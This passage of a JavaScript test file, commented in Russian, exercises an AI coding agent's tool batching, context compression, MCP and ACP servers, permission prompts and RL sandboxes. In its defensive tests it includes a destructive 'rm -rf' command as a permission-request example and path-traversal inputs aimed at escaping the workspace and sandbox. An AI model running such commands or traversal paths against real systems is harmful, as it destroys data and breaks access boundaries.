      assert.equal(m1.promptCaching, true);
      const pubM = maskModel(m1);
      assert.equal(pubM.protocol, 'anthropic');
      assert.equal(pubM.promptCaching, true);
      assert.equal(pubM.apiKey, undefined);
      const m2 = await store.add({ name: 'Auto Anthropic', type: 'cloud', baseUrl: 'https://api.anthropic.com', model: 'claude' });
      assert.equal(m2.protocol, 'anthropic', 'протокол определяется по URL Anthropic');
      const m3 = await store.add({ name: 'Codex', type: 'cloud', baseUrl: 'https://chatgpt.com/backend-api/codex', model: 'gpt-5-codex' });
      assert.equal(m3.protocol, 'responses', 'протокол определяется по Codex URL/модели');
      const upd = await store.update(m1.id, { name: 'Claude 2' });
      assert.equal(upd.protocol, 'anthropic', 'обновление без protocol сохраняет протокол');
      assert.equal(upd.promptCaching, true);
      const store2 = new ModelStore(mdir);
      await store2.init();
      assert.equal(store2.get(m1.id).protocol, 'anthropic');
      assert.equal(store2.get(m1.id).promptCaching, true);
    } finally { fs.rmSync(mdir, { recursive: true, force: true }); }
  } finally {
    await new Promise((r) => srv.close(r));
  }
});

test('agent: смешанные батчи параллельных и последовательных вызовов, runSub', async () => {
  const { planToolBatches, PARALLEL_SAFE_TOOLS } = require('../src/agent');
  assert.ok(PARALLEL_SAFE_TOOLS.has('lsp_diagnostics') && PARALLEL_SAFE_TOOLS.has('lsp_symbols'));
  const tc = (id, name) => ({ id, type: 'function', function: { name, arguments: '{}' } });
  const batches = planToolBatches([tc('1', 'read_file'), tc('2', 'list_dir'), tc('3', 'write_file'), tc('4', 'search_files'), tc('5', 'search_files')], PARALLEL_SAFE_TOOLS);
  assert.equal(batches.length, 3);
  assert.equal(batches[0].parallel, true);
  assert.deepEqual(batches[0].calls.map((c) => c.id), ['1', '2']);
  assert.equal(batches[1].parallel, false);
  assert.deepEqual(batches[1].calls.map((c) => c.id), ['3']);
  assert.equal(batches[2].parallel, true);
  assert.deepEqual(batches[2].calls.map((c) => c.id), ['4', '5']);
  const single = planToolBatches([tc('a', 'read_file')], PARALLEL_SAFE_TOOLS);
  assert.equal(single.length, 1);
  assert.equal(single[0].parallel, false, 'одиночный вызов не требует Promise.all');

  const dir = tmp('agent-mixed');
  try {
    const settings = { permissions: { mode: 'auto', rules: [] }, workspace: dir };
    const permissions = new PermissionManager({ getSettings: () => settings });
    const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions });
    await registry.init();
    fs.writeFileSync(path.join(dir, 'a.txt'), 'AAA', 'utf8');
    fs.writeFileSync(path.join(dir, 'b.txt'), 'BBB', 'utf8');

    const origExec = registry.execute.bind(registry);
    let active = 0, maxActive = 0;
    const log = [];
    const delays = { read_file: 70, write_file: 5, list_dir: 70 };
    registry.execute = async (name, argsJson) => {
      const seq = log.length;
      const args = JSON.parse(argsJson || '{}');
      log.push({ phase: 'start', name, path: args.path, seq });
      active++; maxActive = Math.max(maxActive, active);
      await new Promise((r) => setTimeout(r, delays[name] || 10));
      const out = await origExec(name, argsJson);
      active--;
      log.push({ phase: 'end', name, path: args.path, seq, ok: out.ok });
      return out;
    };
    const responses = [
      {
        content: '', reasoning: '', finish_reason: 'tool_calls', timing: {},
        tool_calls: [
          { id: 'c_read_a', type: 'function', function: { name: 'read_file', arguments: JSON.stringify({ path: 'a.txt' }) } },
          { id: 'c_read_b', type: 'function', function: { name: 'read_file', arguments: JSON.stringify({ path: 'b.txt' }) } },
          { id: 'c_write_c', type: 'function', function: { name: 'write_file', arguments: JSON.stringify({ path: 'c.txt', content: 'CCC' }) } },
          { id: 'c_read_c', type: 'function', function: { name: 'read_file', arguments: JSON.stringify({ path: 'c.txt' }) } },
        ],
      },
      { content: 'Готово: смешанный батч выполнен.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} },
    ];
    const calls = [];
    const engine = { model: 'mock', contextLength: 100000, async chat(opts) { calls.push(opts); return responses.shift(); } };
    const agent = new Agent({ engine, registry, memory: null });
    const session = { id: 'sess-mixed', messages: [], workspace: dir };
    const events = [];
    const out = await agent.run({ session, userMessage: 'смешанный батч', onEvent: (e) => events.push(e) });
    assert.equal(out, 'Готово: смешанный батч выполнен.');
    assert.ok(maxActive >= 2, 'read_file a и b выполняются параллельно');
    const order = log.map((x) => x.phase + ':' + x.name + ':' + (x.path || ''));
    const endA = order.indexOf('end:read_file:a.txt');
    const endB = order.indexOf('end:read_file:b.txt');
    const startWrite = order.indexOf('start:write_file:c.txt');
    const endWrite = order.indexOf('end:write_file:c.txt');
    const startC = order.indexOf('start:read_file:c.txt');
    assert.ok(endA >= 0 && endB >= 0 && startWrite > endA && startWrite > endB, 'write_file стартует после завершения параллельных read_file');
    assert.ok(startC > endWrite, 'read_file c.txt идёт после write_file c.txt');
    assert.ok(maxActive < 4, 'писать и читать одновременно с чтением других файлов не должны');
    const toolMsgs = calls[1].messages.filter((m) => m.role === 'tool');
    assert.deepEqual(toolMsgs.map((m) => m.tool_call_id), ['c_read_a', 'c_read_b', 'c_write_c', 'c_read_c']);
    assert.match(String(toolMsgs[3].content), /CCC/);
    assert.equal(fs.readFileSync(path.join(dir, 'c.txt'), 'utf8'), 'CCC');

    // runSub: два read-only вызова тоже выполняются параллельно
    let subActive = 0, subMax = 0;
    registry.execute = async (name, argsJson) => {
      subActive++; subMax = Math.max(subMax, subActive);
      await new Promise((r) => setTimeout(r, 60));
      const r = await origExec(name, argsJson);
      subActive--;
      return r;
    };
    const subResponses = [
      {
        content: '', reasoning: '', finish_reason: 'tool_calls', timing: {},
        tool_calls: [
          { id: 's1', type: 'function', function: { name: 'read_file', arguments: JSON.stringify({ path: 'a.txt' }) } },
          { id: 's2', type: 'function', function: { name: 'read_file', arguments: JSON.stringify({ path: 'b.txt' }) } },
        ],
      },
      { content: 'Суб-агент прочитал оба файла.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} },
    ];
    const subEngine = { model: 'mock', contextLength: 100000, async chat() { return subResponses.shift(); } };
    const subAgent = new Agent({ engine: subEngine, registry, memory: null });
    const subRes = await subAgent.runSub({ goal: 'прочитай a и b', workspace: dir, maxSteps: 4, session: { id: 'sess-sub-parent', workspace: dir }, confirm: async () => ({ decision: 'allow' }) });
    assert.match(String(subRes.result), /оба файла/);
    assert.ok(subMax >= 2, 'суб-агент распараллеливает read-only вызовы');
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('agent: улучшенный компрессор — защита головы/хвоста, tool-пары, итеративное саммари', async () => {
  const dir = tmp('compress2');
  try {
    const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
    const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
    await registry.init();

    const dummyEngine = { model: 'm', contextLength: 1000, async chat() { return { content: 'ok', tool_calls: [] }; } };
    const a0 = new Agent({ engine: dummyEngine, registry, memory: null });
    const msgs = [
      { role: 'user', content: 'u1' },
      { role: 'assistant', content: null, tool_calls: [{ id: 't1', type: 'function', function: { name: 'x', arguments: '{}' } }] },
      { role: 'tool', tool_call_id: 't1', content: 'r1' },
      { role: 'tool', tool_call_id: 't2', content: 'r2' },
      { role: 'assistant', content: 'a1' },
      { role: 'user', content: 'u2' },
    ];
    assert.equal(a0._safeCompressEnd(msgs, 2), 4, 'граница сдвигается за все tool-ответы');
    assert.equal(a0._safeCompressEnd(msgs, 4), 4);

    const summaryCalls = [];
    const engine = {
      model: 'mock-compress', contextLength: 1400,
      async chat(opts) {
        if (!opts.tools) {
          summaryCalls.push(opts);
          return { content: 'Обновлённое саммари: ' + summaryCalls.length, reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
        }
        return { content: 'Ответ после сжатия.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
      },
    };
    const session = { id: 'sess-c2', messages: [], workspace: dir };
    session.messages.push({ role: 'user', content: 'Исходная цель: собрать релиз v2 и не забыть тесты.', ts: 1 });
    for (let i = 0; i < 5; i++) {
      session.messages.push({ role: 'assistant', content: null, toolCalls: [{ name: 'read_file' }], tool_calls: [{ id: 'x' + i, type: 'function', function: { name: 'read_file', arguments: '{}' } }], ts: 2 + i });
      session.messages.push({ role: 'tool', tool_call_id: 'x' + i, content: 'результат ' + 'данных '.repeat(140), ts: 3 + i });
      session.messages.push({ role: 'assistant', content: 'Шаг ' + i + ': ' + 'подробности '.repeat(60), ts: 4 + i });
    }
    session.compression = { summary: 'Старое саммари', coveredCount: 1, head: 'Исходная цель: собрать релиз v2 и не забыть тесты.' };
    const agent = new Agent({ engine, registry, memory: null });
    const events = [];
    const out = await agent.run({ session, userMessage: 'продолжай', onEvent: (e) => events.push(e) });
    assert.equal(out, 'Ответ после сжатия.');
    assert.ok(session.compression.summary.includes('Обновлённое саммари'));
    assert.equal(session.compression.iterations, 2, 'счётчик итераций сжатия увеличился');
    assert.ok(session.compression.head.includes('Исходная цель'), 'голова диалога сохранена');
    const covered = session.compression.coveredCount;
    assert.notEqual(session.messages[covered] && session.messages[covered].role, 'tool', 'сжатие не начинается с orphan tool-сообщения');
    assert.ok(summaryCalls.length >= 1);
    const sumPrompt = summaryCalls[0].messages[1].content;
    assert.match(sumPrompt, /Предыдущее саммари[\s\S]*Старое саммари/);
    const sys = agent.buildSystemPrompt([], session, []);
    assert.ok(sys.includes('Обновлённое саммари'));
    assert.ok(sys.includes('Исходный запрос пользователя') && sys.includes('Исходная цель'));

    // Многочанковое итеративное саммари
    const multiCalls = [];
    const mEngine = {
      model: 'm', contextLength: 2000,
      async chat(opts) {
        multiCalls.push(opts);
        return { content: 'Саммари-чанк-' + multiCalls.length, reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
      },
    };
    const mAgent = new Agent({ engine: mEngine, registry, memory: null });
    const bigSlice = [];
    for (let i = 0; i < 24; i++) bigSlice.push({ role: i % 2 ? 'assistant' : 'user', content: ('блок ' + i + ' ').repeat(300) });
    const resMulti = await mAgent._summarizeSlice({ slice: bigSlice, prev: 'Прежнее', focusText: '' });
    assert.ok(multiCalls.length >= 3, 'длинный фрагмент: параллельные map-чанки + reduce');
    const mapCalls = multiCalls.filter((c) => /часть \d+ из \d+/.test(c.messages[1].content));
    assert.ok(mapCalls.length >= 2, 'map-вызовы по чанкам');
    const reduceCall = multiCalls.find((c) => /Сводные саммари частей/.test(c.messages[1].content));
    assert.ok(reduceCall, 'reduce-вызов объединяет частичные саммари');
    assert.match(reduceCall.messages[1].content, /Прежнее/);
    assert.match(reduceCall.messages[1].content, /Саммари-чанк-/);
    assert.ok(resMulti.partials.length >= 2, 'сохранены частичные саммари (для эпох)');
    assert.ok(resMulti.summary.startsWith('Саммари-чанк-'), 'итоговое саммари из reduce-вызова');

    // shrinkWorking: сокращает старые tool-результаты, не трогая system и хвост
    const work = [
      { role: 'system', content: 'S'.repeat(5000) },
      { role: 'assistant', content: 'A'.repeat(6000) },
      { role: 'tool', tool_call_id: 't', content: 'T'.repeat(3000) },
    ];
    for (let i = 0; i < 14; i++) work.push({ role: 'tool', tool_call_id: 'k' + i, content: 'x'.repeat(200) });
    work.push({ role: 'user', content: 'свежий вопрос' });
    mAgent.shrinkWorking(work);
    assert.equal(work[0].content.length, 5000, 'system не тронут');
    assert.match(work[2].content, /сокращён при сжатии/);
    assert.equal(work[work.length - 1].content, 'свежий вопрос', 'хвост не тронут');
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('mcp-server: MCP-сервер INFINITY-AGENT (stdio и JSON-RPC: tools/resources/prompts)', async () => {
  const { PassThrough } = require('stream');
  const { McpServer, serveStdio, listWorkspaceResources, PROTOCOL_VERSION } = require('../src/mcp-server');
  const dir = tmp('mcp-server');
  try {
    const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
    const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
    await registry.init();
    fs.writeFileSync(path.join(dir, 'hello.txt'), 'Привет MCP', 'utf8');
    fs.mkdirSync(path.join(dir, 'data'), { recursive: true });
    fs.writeFileSync(path.join(dir, 'data', 'secret.json'), '{"secret": true}', 'utf8');
    const server = new McpServer({ registry, version: '1.9.0', getRoot: () => dir });

    const init = await server.handleMessage({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-03-26', clientInfo: { name: 'test-client' } } });
    assert.equal(init.id, 1);
    assert.equal(init.result.protocolVersion, '2025-03-26');
    assert.ok(init.result.capabilities.tools && init.result.capabilities.resources && init.result.capabilities.prompts);
    assert.equal(init.result.serverInfo.name, 'infinity-agent');
    assert.ok(init.result.instructions.includes('INFINITY-AGENT'));
    // несовместимая версия → наша
    const init2 = await server.handleMessage({ jsonrpc: '2.0', id: 2, method: 'initialize', params: { protocolVersion: '1999-01-01' } });
    assert.equal(init2.result.protocolVersion, PROTOCOL_VERSION);
    // уведомление не требует ответа
    assert.equal(await server.handleMessage({ jsonrpc: '2.0', method: 'notifications/initialized' }), null);
    assert.equal(await server.handleMessage({ jsonrpc: '2.0', method: 'notifications/cancelled', params: {} }), null);
    const ping = await server.handleMessage({ jsonrpc: '2.0', id: 3, method: 'ping' });
    assert.deepEqual(ping.result, {});

    // tools/list включает инструменты агента, включая новые LSP/RL
    const tl = await server.handleMessage({ jsonrpc: '2.0', id: 4, method: 'tools/list' });
    const names = tl.result.tools.map((t) => t.name);
    for (const n of ['read_file', 'write_file', 'run_command', 'lsp_diagnostics', 'lsp_symbols', 'rl_reset', 'rl_step']) assert.ok(names.includes(n), 'нет инструмента ' + n);
    const readSchema = tl.result.tools.find((t) => t.name === 'read_file');
    assert.equal(readSchema.inputSchema.type, 'object');
    assert.ok(readSchema.description.length > 0);

    // tools/call: безопасный инструмент выполняется
    const call = await server.handleMessage({ jsonrpc: '2.0', id: 5, method: 'tools/call', params: { name: 'read_file', arguments: { path: 'hello.txt' } } });
    assert.ok(!call.result.isError);
    assert.match(call.result.content[0].text, /Привет MCP/);
    // неизвестный инструмент → isError
    const badCall = await server.handleMessage({ jsonrpc: '2.0', id: 6, method: 'tools/call', params: { name: 'no_such_tool', arguments: {} } });
    assert.equal(badCall.result.isError, true);
    assert.match(badCall.result.content[0].text, /не найден/i);
    // рискованный инструмент без подтверждения (режим ask) → отказ политики разрешений
    const risky = await server.handleMessage({ jsonrpc: '2.0', id: 7, method: 'tools/call', params: { name: 'run_command', arguments: { command: 'echo nope' } } });
    assert.equal(risky.result.isError, true);
    assert.match(risky.result.content[0].text, /подтверждения|недоступен|запрещ/i);
    // write_file — безопасный (не risky), пишет в рабочую папку
    const wcall = await server.handleMessage({ jsonrpc: '2.0', id: 8, method: 'tools/call', params: { name: 'write_file', arguments: { path: 'from-mcp.txt', content: 'MCP wrote' } } });
    assert.ok(!wcall.result.isError);
    assert.equal(fs.readFileSync(path.join(dir, 'from-mcp.txt'), 'utf8'), 'MCP wrote');

    // resources: список файлов рабочей папки (data исключена), чтение, защита от path traversal
    const resources = await server.handleMessage({ jsonrpc: '2.0', id: 9, method: 'resources/list' });
    const uris = resources.result.resources.map((r) => r.uri);
    assert.ok(uris.includes('ferst://workspace/hello.txt'));
    assert.ok(!uris.some((u) => u.includes('/data/')), 'data/ не отдаётся как ресурс');
    const readRes = await server.handleMessage({ jsonrpc: '2.0', id: 10, method: 'resources/read', params: { uri: 'ferst://workspace/hello.txt' } });
    assert.equal(readRes.result.contents[0].text, 'Привет MCP');
    const traversal = await server.handleMessage({ jsonrpc: '2.0', id: 11, method: 'resources/read', params: { uri: 'ferst://workspace/..%2Foutside.txt' } });
    assert.ok(traversal.error && /вне рабочей папки/i.test(traversal.error.message));
    const templates = await server.handleMessage({ jsonrpc: '2.0', id: 12, method: 'resources/templates/list' });
    assert.ok(templates.result.resourceTemplates.some((t) => t.uriTemplate === 'ferst://workspace/{path}'));

    // prompts
    const pl = await server.handleMessage({ jsonrpc: '2.0', id: 13, method: 'prompts/list' });
    assert.ok(pl.result.prompts.some((p) => p.name === 'plan_task'));
    const pg = await server.handleMessage({ jsonrpc: '2.0', id: 14, method: 'prompts/get', params: { name: 'plan_task', arguments: { task: 'написать отчёт' } } });
    assert.match(pg.result.messages[0].content.text, /написать отчёт/);
    const pgBad = await server.handleMessage({ jsonrpc: '2.0', id: 15, method: 'prompts/get', params: { name: 'missing' } });
    assert.equal(pgBad.error.code, -32602);

    // ошибки JSON-RPC и batch
    const noMethod = await server.handleMessage({ jsonrpc: '2.0', id: 16, method: 'unknown/method' });
    assert.equal(noMethod.error.code, -32601);
    const batch = await server.handleMessage([{ jsonrpc: '2.0', id: 17, method: 'ping' }, { jsonrpc: '2.0', id: 18, method: 'tools/list' }]);
    assert.equal(batch.length, 2);
    assert.equal(batch[0].id, 17);
    assert.ok(Array.isArray(batch[1].result.tools));

    // listWorkspaceResources напрямую
    const resList = listWorkspaceResources(dir);
    assert.ok(resList.some((r) => r.name === 'hello.txt'));

    // stdio-транспорт: построчный JSON-RPC через потоки
    const input = new PassThrough();
    const output = new PassThrough();
    const chain = serveStdio(server, { input, output });
    const got = await new Promise((resolve, reject) => {
      let buf = '';
      const timer = setTimeout(() => reject(new Error('stdout MCP не ответил')), 3000);
      output.on('data', (d) => {
        buf += d.toString('utf8');
        const nl = buf.indexOf('\n');
        if (nl >= 0) { clearTimeout(timer); resolve(JSON.parse(buf.slice(0, nl))); }
      });
      input.write(JSON.stringify({ jsonrpc: '2.0', id: 99, method: 'initialize', params: {} }) + '\n');
    });
    assert.equal(got.id, 99);
    assert.equal(got.result.serverInfo.name, 'infinity-agent');
    input.end();
    await chain;
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('acp: ACP-сервер для IDE — протокол, разрешения, отмена и адаптер агента', async () => {
  const { PassThrough } = require('stream');
  const { AcpServer, createAgentAcpRunner, serveAcpStdio } = require('../src/acp');
  const dir = tmp('acp');
  try {
    const sent = [];
    const server = new AcpServer({ send: (m) => sent.push(m) });
    const init = await server.handleMessage({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: 1, clientCapabilities: {} } });
    assert.equal(init.result.protocolVersion, 1);
    assert.equal(init.result.agentInfo.name, 'INFINITY-AGENT');
    assert.equal(init.result.agentCapabilities.loadSession, true);
    const badNew = await server.handleMessage({ jsonrpc: '2.0', id: 2, method: 'session/new', params: { cwd: path.join(dir, 'missing-dir') } });
    assert.equal(badNew.error.code, -32602);
    const created = await server.handleMessage({ jsonrpc: '2.0', id: 3, method: 'session/new', params: { cwd: dir } });
    const sessionId = created.result.sessionId;
    assert.ok(sessionId);
    assert.ok(created.result.modes.availableModes.some((m) => m.id === 'plan'));
    // загрузка сессии / неизвестная сессия
    const loaded = await server.handleMessage({ jsonrpc: '2.0', id: 4, method: 'session/load', params: { sessionId, cwd: dir } });
    assert.ok(loaded.result.modes);
    const loadUnknown = await server.handleMessage({ jsonrpc: '2.0', id: 5, method: 'session/load', params: { sessionId: 'nope' } });
    assert.equal(loadUnknown.error.code, -32002);
    // plan mode
    const setMode = await server.handleMessage({ jsonrpc: '2.0', id: 6, method: 'session/set_mode', params: { sessionId, modeId: 'plan' } });
    assert.equal(setMode.result.modes.currentModeId, 'plan');
    const badMode = await server.handleMessage({ jsonrpc: '2.0', id: 7, method: 'session/set_mode', params: { sessionId, modeId: 'weird' } });
    assert.equal(badMode.error.code, -32602);
    // prompt без раннера
    const noRunner = await server.handleMessage({ jsonrpc: '2.0', id: 8, method: 'session/prompt', params: { sessionId, prompt: [{ type: 'text', text: 'привет' }] } });
    assert.equal(noRunner.error.code, -32603);
    const emptyPrompt = await server.handleMessage({ jsonrpc: '2.0', id: 9, method: 'session/prompt', params: { sessionId, prompt: [] } });
    assert.equal(emptyPrompt.error.code, -32602);

    // prompt с раннером и запросом разрешения (allow)
    const sent2 = [];
    const srv2 = new AcpServer({
      send: (m) => sent2.push(m),
      runPrompt: async ({ emit, requestPermission, promptText, session }) => {
        emit({ sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: 'Получено: ' + promptText } });
        const perm = await requestPermission({ toolCallId: 'tc-1', title: 'run_command: rm -rf', kind: 'execute', rawInput: 'rm -rf' });
        session.lastPermission = perm;
        emit({ sessionUpdate: 'tool_call_update', toolCallId: 'tc-1', status: perm.allowed ? 'completed' : 'failed' });
        return { stopReason: perm.allowed ? 'end_turn' : 'cancelled' };
      },
    });
    const c2 = await srv2.handleMessage({ jsonrpc: '2.0', id: 1, method: 'session/new', params: { cwd: dir } });
    const sid2 = c2.result.sessionId;
    const promptP = srv2.handleMessage({ jsonrpc: '2.0', id: 2, method: 'session/prompt', params: { sessionId: sid2, prompt: [{ type: 'text', text: 'сделай' }, { type: 'resource_link', uri: 'file:///x', name: 'x' }] } });
    await new Promise((r) => setTimeout(r, 20));
    const permReq = sent2.find((m) => m.method === 'session/request_permission');
    assert.ok(permReq, 'сервер запросил разрешение у клиента');
    assert.equal(permReq.params.toolCall.toolCallId, 'tc-1');
    assert.equal(permReq.params.options[0].optionId, 'allow');
    const updates1 = sent2.filter((m) => m.method === 'session/update');
    assert.ok(updates1.some((u) => u.params.update.sessionUpdate === 'agent_message_chunk' && /Получено: сделай/.test(u.params.update.content.text)));
    // отвечаем allow
    assert.equal(await srv2.handleMessage({ jsonrpc: '2.0', id: permReq.id, result: { outcome: { outcome: 'selected', optionId: 'allow' } } }), null);
    const pr = await promptP;
    assert.equal(pr.result.stopReason, 'end_turn');
    assert.equal(srv2.sessions.get(sid2).lastPermission.allowed, true);
    const upd2 = sent2.filter((m) => m.method === 'session/update' && m.params.update.sessionUpdate === 'tool_call_update');
    assert.equal(upd2[upd2.length - 1].params.update.status, 'completed');
    // повторный prompt отклонён (busy не остался), затем проверяем deny
    const promptP2 = srv2.handleMessage({ jsonrpc: '2.0', id: 3, method: 'session/prompt', params: { sessionId: sid2, prompt: [{ type: 'text', text: 'ещё раз' }] } });
    await new Promise((r) => setTimeout(r, 20));
    const permReq2 = sent2.filter((m) => m.method === 'session/request_permission').pop();
    await srv2.handleMessage({ jsonrpc: '2.0', id: permReq2.id, result: { outcome: { outcome: 'selected', optionId: 'reject' } } });
    const pr2 = await promptP2;
    assert.equal(pr2.result.stopReason, 'cancelled');
    assert.equal(srv2.sessions.get(sid2).lastPermission.allowed, false);

    // отмена session/cancel прерывает prompt
    const srv3 = new AcpServer({
      send: () => {},
      runPrompt: ({ signal }) => new Promise((resolve) => {
        signal.addEventListener('abort', () => resolve({ stopReason: 'cancelled' }), { once: true });
        setTimeout(() => resolve({ stopReason: 'end_turn' }), 2000).unref?.();
      }),
    });
    const c3 = await srv3.handleMessage({ jsonrpc: '2.0', id: 1, method: 'session/new', params: { cwd: dir } });
    const sid3 = c3.result.sessionId;
    const p3 = srv3.handleMessage({ jsonrpc: '2.0', id: 2, method: 'session/prompt', params: { sessionId: sid3, prompt: [{ type: 'text', text: 'долго' }] } });
    await new Promise((r) => setTimeout(r, 20));
    assert.equal(await srv3.handleMessage({ jsonrpc: '2.0', method: 'session/cancel', params: { sessionId: sid3 } }), null);
    const r3 = await p3;
    assert.equal(r3.result.stopReason, 'cancelled');

    // Адаптер агента: события → session/update, confirm → request_permission, plan mode → PLAN_MODE_TOOLS
    let capturedAllowed = null;
    let confirmArg = null;
    const mockAgent = {
      async run(opts) {
        capturedAllowed = opts.allowedTools || null;
        opts.onEvent({ type: 'reasoning', text: 'думаю' });
        opts.onEvent({ type: 'content', text: 'привет' });
        opts.onEvent({ type: 'tool_call', id: 't1', name: 'read_file', args: 'path: a.txt' });
        opts.onEvent({ type: 'tool_result', id: 't1', name: 'read_file', ok: true, resultPreview: 'AAA', ms: 5 });
        const c = await opts.confirm({ tool: 'run_command', argsPreview: 'echo hi', reason: 'терминал' });
        confirmArg = c;
        return 'итог';
      },
    };
    const runner = createAgentAcpRunner({ agent: mockAgent });
    const updates = [];
    const permCalls = [];
    const res = await runner({
      session: { sessionId: 's1', cwd: dir, messages: [], createdAt: 1 }, promptText: 'сделай', modeId: 'plan', signal: new AbortController().signal,
      emit: (u) => updates.push(u),
      requestPermission: async (tc) => { permCalls.push(tc); return { allowed: true }; },
    });
    assert.equal(res.stopReason, 'end_turn');
    assert.equal(confirmArg.decision, 'allow');
    assert.ok(Array.isArray(capturedAllowed) && capturedAllowed.includes('read_file') && !capturedAllowed.includes('write_file'), 'plan mode ограничивает инструменты');
    assert.ok(updates.some((u) => u.sessionUpdate === 'agent_thought_chunk' && u.content.text === 'думаю'));
    assert.ok(updates.some((u) => u.sessionUpdate === 'agent_message_chunk' && u.content.text === 'привет'));
    const tcCall = updates.find((u) => u.sessionUpdate === 'tool_call');
    assert.ok(tcCall && tcCall.kind === 'read' && tcCall.status === 'in_progress');
    const tcUpd = updates.find((u) => u.sessionUpdate === 'tool_call_update');
    assert.ok(tcUpd && tcUpd.status === 'completed' && tcUpd.content[0].content.text === 'AAA');
    assert.equal(permCalls.length, 1);
    assert.equal(permCalls[0].kind, 'execute');
    assert.match(permCalls[0].title, /run_command/);

    // deny в адаптере
    const runnerDeny = createAgentAcpRunner({ agent: { async run(opts) { const c = await opts.confirm({ tool: 'run_command', argsPreview: 'bad' }); return c.decision; } } });
    let denyDecision = null;
    await runnerDeny({
      session: { sessionId: 's2', cwd: dir, messages: [] }, promptText: 'x', modeId: 'default', signal: new AbortController().signal,
      emit: () => {}, requestPermission: async () => { denyDecision = 'deny'; return { allowed: false }; },
    });
    assert.equal(denyDecision, 'deny');

    // stdio транспорт
    const srv4 = new AcpServer({ runPrompt: async () => ({ stopReason: 'end_turn' }) });
    const input = new PassThrough();
    const output = new PassThrough();
    serveAcpStdio(srv4, { input, output });
    const line = await new Promise((resolve, reject) => {
      let buf = '';
      const timer = setTimeout(() => reject(new Error('ACP stdout не ответил')), 3000);
      output.on('data', (d) => {
        buf += d.toString('utf8');
        const nl = buf.indexOf('\n');
        if (nl >= 0) { clearTimeout(timer); resolve(JSON.parse(buf.slice(0, nl))); }
      });
      input.write(JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: 1 } }) + '\n');
    });
    assert.equal(line.id, 1);
    assert.equal(line.result.protocolVersion, 1);
    input.end();
    srv4.dispose();
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('rl: RL-окружения — reset/step/reward, песочницы, baseline-политика и инструменты', async () => {
  const { RLManager } = require('../src/rl');
  const mgr = new RLManager();
  try {
    const envs = mgr.listEnvironments();
    assert.deepEqual(envs.map((e) => e.id).sort(), ['code_fix', 'logic', 'math', 'shell']);
    // logic: продолжение последовательности — baseline и ручной шаг
    const rLogic = await mgr.reset('logic', { seed: 21, maxSteps: 2 });
    const logicEnv = mgr.sessions.get(rLogic.sessionId).env;
    assert.match(rLogic.observation, /последовательность|закономерность/i);
    const logicStep = await mgr.step(rLogic.sessionId, String(logicEnv.task.answer));
    assert.equal(logicStep.reward, 1);
    assert.equal(logicStep.info.success, true);
    mgr.close(rLogic.sessionId);

    // math: неверный ответ → reward 0, верный → 1, done
    const rMath = await mgr.reset('math', { seed: 11, maxSteps: 3 });
    assert.ok(rMath.sessionId && rMath.observation && rMath.task && rMath.task.id);
    const mathEnv = mgr.sessions.get(rMath.sessionId).env;
    const wrong = await mgr.step(rMath.sessionId, '999999999');
    assert.equal(wrong.reward, 0);
    assert.equal(wrong.done, false);
    assert.equal(wrong.info.steps, 1);
    const right = await mgr.step(rMath.sessionId, 'Ответ: ' + mathEnv.task.answer);
    assert.equal(right.reward, 1);
    assert.equal(right.done, true);
    assert.equal(right.info.success, true);
    assert.equal(right.info.totalReward, 1);
    const afterDone = await mgr.step(rMath.sessionId, String(mathEnv.task.answer));
    assert.equal(afterDone.reward, 0);
    assert.equal(afterDone.done, true);
    mgr.close(rMath.sessionId);

    // shell: запись файла в песочницу, защита от path traversal, очистка песочницы
    const rShell = await mgr.reset('shell', { seed: 5, maxSteps: 4 });
    const shellEnv = mgr.sessions.get(rShell.sessionId).env;
    const sandboxDir = shellEnv.sandbox;
    assert.ok(fs.existsSync(sandboxDir));
    const trav = await mgr.step(rShell.sessionId, { write: { path: '../evil-ferst-rl.txt', content: 'x' } });
    assert.match(trav.observation, /вне песочницы/i);
    assert.equal(fs.existsSync(path.join(path.dirname(sandboxDir), 'evil-ferst-rl.txt')), false);
    const solved = await mgr.step(rShell.sessionId, { write: { path: shellEnv.task.file, content: shellEnv.task.expected } });
    assert.equal(solved.reward, 1);
    assert.equal(solved.done, true);
    assert.equal(solved.info.success, true);
    assert.equal(mgr.close(rShell.sessionId), true);
    assert.equal(fs.existsSync(sandboxDir), false, 'песочница удалена после close()');

    // shell-команда как строка (кроссплатформенно) и затем решение через write
    const rShell2 = await mgr.reset('shell', { seed: 8, maxSteps: 4 });
    const shellEnv2 = mgr.sessions.get(rShell2.sessionId).env;
    const pingCmd = await mgr.step(rShell2.sessionId, 'echo ferst-rl-shell-ok');
    assert.match(pingCmd.observation, /exit_code: 0/);
    assert.match(pingCmd.observation, /ferst-rl-shell-ok/);
    assert.equal(pingCmd.reward, 0);
    const b64 = Buffer.from(String(shellEnv2.task.expected), 'utf8').toString('base64');
    const cmd = `node -e "require('fs').writeFileSync('${shellEnv2.task.file}', Buffer.from('${b64}','base64'))"`;
    const cmdRes = await mgr.step(rShell2.sessionId, cmd);
    assert.equal(cmdRes.reward, 1);
    assert.equal(cmdRes.info.success, true);
    mgr.close(rShell2.sessionId);

    // code_fix: запись исправленного файла → тесты проходят
    const rCode = await mgr.reset('code_fix', { seed: 3, maxSteps: 5 });
    const codeEnv = mgr.sessions.get(rCode.sessionId).env;
    assert.match(rCode.observation, /lib\.js/);
    const readObs = await mgr.step(rCode.sessionId, { read: 'lib.js' });
    assert.match(readObs.observation, /function/);
